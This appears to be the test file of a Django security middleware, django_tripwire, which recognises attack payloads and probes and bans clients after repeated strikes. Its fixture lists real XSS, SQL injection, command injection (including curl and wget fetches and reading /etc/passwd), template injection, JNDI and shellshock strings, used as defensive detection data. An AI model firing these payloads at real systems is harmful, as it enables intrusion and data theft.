import importlib
import sys
import time
from io import StringIO

from django import forms
from django.core.cache import cache
from django.core.exceptions import ImproperlyConfigured
from django.core.management import call_command
from django.http import HttpResponse
from django.test import RequestFactory, SimpleTestCase, override_settings

from django_tripwire.apps import deploy_checks
from django_tripwire.core import (
    MAX_INSPECTED,
    client_network,
    is_banned,
    payload,
    signature,
    unban,
)
from django_tripwire.forms import check_data, check_form
from django_tripwire.signals import client_banned


class ContactForm(forms.Form):
    name = forms.CharField()
    message = forms.CharField(widget=forms.Textarea)


# Real payloads, as scanners and pentesters send them.
ATTACKS = {
    "xss": [
        "<script>alert(1)</script>",
        '"><svg/onload=alert(1)>',
        "'><img src=x onerror=prompt(document.domain)>",
        "<iframe src=javascript:alert(1)>",
        "javascript:alert(document.cookie)",
        "<details open ontoggle=confirm('x')>",
        "';alert(String.fromCharCode(88,83,83))//",
        "data:text/html;base64,PHNjcmlwdD4=",
        "<body onpageshow=alert`1`>",
        "%253Cscript%253Ealert(1)%253C/script%253E",
    ],
    "sql injection": [
        "1' UNION SELECT username, password FROM users--",
        "1 union/**/all/**/select null,null",
        "1' or '1'='1",
        "admin'--",
        "1 AND 1=1",
        "1' AND SLEEP(5)#",
        "1'; WAITFOR DELAY '0:0:5'--",
        "1; DROP TABLE users",
        "' and extractvalue(1,concat(0x7e,@@version))",
        "1 and (select 1 from information_schema.tables)",
    ],
    "command injection": [
        "; cat /etc/hosts",
        "| id",
        "`whoami`",
        "$(curl http://example.com)",
        "&& wget -q http://example.com/x",
    ],
    "template injection": [
        "{{7*7}}",
        "${7*7}",
        "<%= 7 * 7 %>",
        "{{config.items()}}",
        "{{''.__class__.__mro__}}",
    ],
    "jndi": ["${jndi:ldap://example.com/a}", "${${lower:j}ndi:ldap://x}"],
    "file inclusion": [
        "../../../../etc/passwd",
        "..\\..\\windows\\win.ini",
        "file:///etc/passwd",
        "php://filter/convert.base64-encode/resource=index",
        "http://169.254.169.254/latest/meta-data/",
    ],
    "callback": ["http://abc123.oastify.com", "x.interact.sh"],
}

# Things people type into search fields and contact forms.
ORDINARY = [
    "Vorsorgeausweis 2026",
    "Wie hoch ist der Umwandlungssatz?",
    "Herr O'Brien and Mrs. D'Angelo",
    "Rente & Kapital -- was lohnt sich?",
    "Please confirm (by email) that you received my form.",
    "I moved; update my address please.",
    "Je m'appelle José, j'ai 45 ans; quelle est ma rente?",
    "select union members",
    "Ich <3 Profond",
    "a < b and c > d",
    "50% Kapital, 50% Rente",
    "Is 1 = 1 in the calculation? Yes",
    "Meeting at 10:00; call me on +41 44 123 45 67",
    "info@example.com",
    "https://www.profond.ch/de/vorsorge/",
    "Lohn: CHF 85'000.-",
    'Er sagte: "Bitte bis Ende Monat" -- danke!',
    "Kinder (2) und Ehefrau",
    "Wohnort: St. Gallen / Zürich",
    "Wartezeit... / Frist",
    "C:/Users/scan.pdf",
    "Notiz: {Entwurf}",
    "#Vorsorge",
]


class PayloadTests(SimpleTestCase):
    def test_attacks_are_recognized(self):
        for reason, values in ATTACKS.items():
            for value in values:
                with self.subTest(value=value):
                    self.assertEqual(payload(value), reason)

    def test_ordinary_text_is_not(self):
        for value in ORDINARY:
            with self.subTest(value=value):
                self.assertIsNone(payload(value))

    def test_hostile_input_takes_linear_time(self):
        # Every request runs the patterns on what the client sent. One which
        # can match the same text more than one way (``(\s|/\*.*?\*/)+``
        # did) takes seconds or forever on input like this.
        fragments = [
            " /**/",
            "/*",
            "/**",
            "' ",
            "'",
            " or",
            " on",
            "<",
            "< ",
            "{{",
            "${",
            "$(",
            ";",
            "`",
            "a' or b ",
            "1",
            "x",
            " ",
            ".",
            "../",
            "union ",
            "union/**/",
            "<svg ",
            "javascript",
            "%25",
            "%",
        ]
        for fragment in fragments:
            for prefix in ("", "union", "'", "<"):
                value = prefix + fragment * (MAX_INSPECTED // len(fragment))
                with self.subTest(prefix=prefix, fragment=fragment):
                    start = time.perf_counter()
                    payload(value)
                    self.assertLess(time.perf_counter() - start, 0.1)

    def test_only_the_start_of_long_values_is_inspected(self):
        self.assertEqual(payload("<script>" + "x" * MAX_INSPECTED), "xss")
        self.assertIsNone(payload("x" * MAX_INSPECTED + "<script>"))

    def test_nul_bytes(self):
        self.assertEqual(payload("report\x00.pdf"), "nul byte")
        self.assertEqual(payload("report%00.pdf"), "nul byte")


class SignatureTests(SimpleTestCase):
    def sig(self, path, **headers):
        return signature(RequestFactory().get(path, headers=headers))

    def test_probes_are_recognized(self):
        self.assertEqual(self.sig("/wp-login.php"), "probed path")
        self.assertEqual(self.sig("/.env"), "probed path")
        self.assertEqual(self.sig("/.git/config"), "probed path")
        self.assertEqual(self.sig("/WEB-INF/web.xml"), "probed path")
        self.assertEqual(self.sig("/static/../../etc/passwd"), "file inclusion")
        self.assertEqual(
            self.sig("/?q=1%27%20UNION%20SELECT%20password"), "sql injection"
        )
        self.assertEqual(self.sig("/?q=1'+or+'1'='1"), "sql injection")
        self.assertEqual(self.sig("/?q=%3Cscript%3Ealert(1)"), "xss")
        self.assertEqual(self.sig("/search/%3Csvg%20onload=alert(1)%3E/"), "xss")
        self.assertEqual(self.sig("/?x=${jndi:ldap://x}"), "jndi")
        self.assertEqual(self.sig("/?name={{7*7}}"), "template injection")
        self.assertEqual(self.sig("/", **{"User-Agent": "sqlmap/1.8"}), "scanner")

    def test_headers(self):
        self.assertEqual(self.sig("/", **{"X-Api-Version": "${jndi:ldap://x}"}), "jndi")
        self.assertEqual(
            self.sig("/", **{"X-Forwarded-Host": "a.oastify.com"}), "callback"
        )
        self.assertEqual(self.sig("/", Cookie="a=() { :; }; /bin/id"), "shellshock")
        self.assertEqual(self.sig("/", Referer="https://x/?q=<script>"), "xss")
        # Only Referer and User-Agent are checked for everything else:
        # cookies and the like legitimately carry all sorts of syntax.
        self.assertIsNone(self.sig("/", Cookie="consent={\"a\":'1'--}"))

    def test_nul_bytes_are_probes(self):
        self.assertEqual(self.sig("/shell.php%00.jpg"), "nul byte")
        self.assertEqual(self.sig("/%00.env"), "nul byte")
        self.assertEqual(self.sig("/image%00.jpg"), "nul byte")
        self.assertEqual(self.sig("/?file=report%00"), "nul byte")
        self.assertEqual(self.sig("/", Referer="x\x00y"), "nul byte")

    def test_ordinary_requests_are_not(self):
        self.assertIsNone(self.sig("/"))
        self.assertIsNone(self.sig("/.well-known/acme-challenge/abc"))
        self.assertIsNone(self.sig("/de/suche/?q=select+union+members"))
        self.assertIsNone(self.sig("/search/?q=O'Brien and 2026"))
        self.assertIsNone(self.sig("/?utm_source=newsletter&utm_campaign=2026-12"))
        self.assertIsNone(self.sig("/", **{"User-Agent": "Mozilla/5.0 Firefox/140"}))
        self.assertIsNone(
            self.sig("/", Referer="https://www.google.com/search?q=profond")
        )

    def test_payloads_in_the_admin_are_not_probes(self):
        self.assertIsNone(self.sig("/admin/pages/page/?q=<script"))
        self.assertIsNone(self.sig("/admin/", Referer="https://x/admin/?q=javascript:"))
        self.assertEqual(self.sig("/admin/.env"), "probed path")
        self.assertEqual(
            self.sig("/admin/?q=${jndi:ldap://x}", **{"X-A": "${jndi:x}"}), "jndi"
        )

    @override_settings(TRIPWIRE_SIGNATURE=lambda request: "always")
    def test_the_signature_is_replaceable(self):
        self.assertEqual(self.sig("/"), "always")


class FormTests(SimpleTestCase):
    def setUp(self):
        cache.clear()

    def tearDown(self):
        cache.clear()

    def test_payloads_in_forms_count_as_strikes(self):
        request = RequestFactory().post("/", {"name": "x", "message": "<script>"})
        form = ContactForm(request.POST)
        for _i in range(3):
            self.assertEqual(check_form(request, form), "xss")
        self.assertTrue(is_banned("127.0.0.1"))

    def test_ordinary_submissions_are_not(self):
        for value in ORDINARY:
            request = RequestFactory().post("/", {"name": "x", "message": value})
            self.assertIsNone(check_form(request, ContactForm(request.POST)))
        self.assertFalse(is_banned("127.0.0.1"))

    def test_fields_can_be_excluded(self):
        request = RequestFactory().post("/", {"html": "<iframe src=x>"})
        self.assertIsNone(check_data(request, request.POST, exclude={"html"}))
        self.assertEqual(check_data(request, {"html": "<iframe src=x>"}), "xss")


class BanTests(SimpleTestCase):
    def setUp(self):
        cache.clear()

    def tearDown(self):
        cache.clear()

    def test_three_strikes_ban_the_client(self):
        banned = []

        def receiver(**kwargs):
            banned.append((kwargs["network"], kwargs["reason"]))

        client_banned.connect(receiver)
        self.addCleanup(client_banned.disconnect, receiver)

        for _i in range(2):
            self.assertEqual(self.client.get("/.env").status_code, 404)
        self.assertEqual(self.client.get("/.env").status_code, 418)
        self.assertEqual(banned, [("127.0.0.1", "probed path")])

        response = self.client.get("/")
        self.assertEqual(response.status_code, 418)
        self.assertIn(b"blocked", response.content)
        self.assertIn(b"I'm a teapot", response.content)

        # Other clients are not affected.
        self.assertEqual(self.client.get("/", REMOTE_ADDR="192.0.2.1").status_code, 200)

        out = StringIO()
        call_command("tripwire_unban", "127.0.0.1", stdout=out)
        self.assertEqual(out.getvalue().strip(), "Unbanned 127.0.0.1.")
        self.assertEqual(self.client.get("/").status_code, 200)
        self.assertFalse(unban("127.0.0.1"))

    def test_nul_bytes_in_the_path_count_end_to_end(self):
        for _i in range(3):
            self.client.get("/%00.env")
        self.assertEqual(self.client.get("/").status_code, 418)

    def test_an_ipv6_client_is_its_64(self):
        self.assertEqual(client_network("2001:db8:1:2:3::4"), "2001:db8:1:2::")
        for i in range(3):
            self.client.get("/.env", REMOTE_ADDR=f"2001:db8:1:2::{i + 1}")
        response = self.client.get("/", REMOTE_ADDR="2001:db8:1:2::99")
        self.assertEqual(response.status_code, 418)

    @override_settings(TRIPWIRE_ALLOWLIST=["127.0.0.0/8"])
    def test_allowlisted_clients_are_never_banned(self):
        for _i in range(5):
            self.client.get("/.env")
        self.assertEqual(self.client.get("/").status_code, 200)

    @override_settings(TRIPWIRE_ENABLED=False)
    def test_can_be_disabled(self):
        for _i in range(5):
            self.client.get("/.env")
        self.assertEqual(self.client.get("/").status_code, 200)

    @override_settings(
        TRIPWIRE_CLIENT_IP=lambda request: request.headers["X-Real-IP"],
        TRIPWIRE_BANNED_VIEW=lambda request: HttpResponse("Gone", status=410),
        TRIPWIRE_STRIKES=1,
    )
    def test_client_ip_and_response_are_configurable(self):
        self.client.get("/.env", headers={"X-Real-IP": "198.51.100.7"})
        response = self.client.get("/", headers={"X-Real-IP": "198.51.100.7"})
        self.assertEqual((response.status_code, response.content), (410, b"Gone"))
        response = self.client.get("/", headers={"X-Real-IP": "198.51.100.8"})
        self.assertEqual(response.status_code, 200)

    @override_settings(TRIPWIRE_STRIKES=2, TRIPWIRE_WINDOW=600)
    def test_strikes_count_within_the_window_only(self):
        self.client.get("/.env")
        cache.delete("tripwire:strikes:127.0.0.1")  # The window passes.
        self.client.get("/.env")
        self.assertEqual(self.client.get("/").status_code, 200)


class CheckTests(SimpleTestCase):
    def test_deploy_checks_warn_about_unshared_caches(self):
        self.assertEqual(
            [error.id for error in deploy_checks()], ["django_tripwire.W002"]
        )
        with override_settings(
            CACHES={
                "default": {"BACKEND": "django.core.cache.backends.dummy.DummyCache"}
            }
        ):
            self.assertEqual(
                [error.id for error in deploy_checks()], ["django_tripwire.W001"]
            )

    def test_the_middleware_requires_the_app(self):
        module = sys.modules.pop("django_tripwire.middleware")
        self.addCleanup(sys.modules.__setitem__, "django_tripwire.middleware", module)
        with (
            self.modify_settings(INSTALLED_APPS={"remove": "django_tripwire"}),
            self.assertRaises(ImproperlyConfigured),
        ):
            importlib.import_module("django_tripwire.middleware")
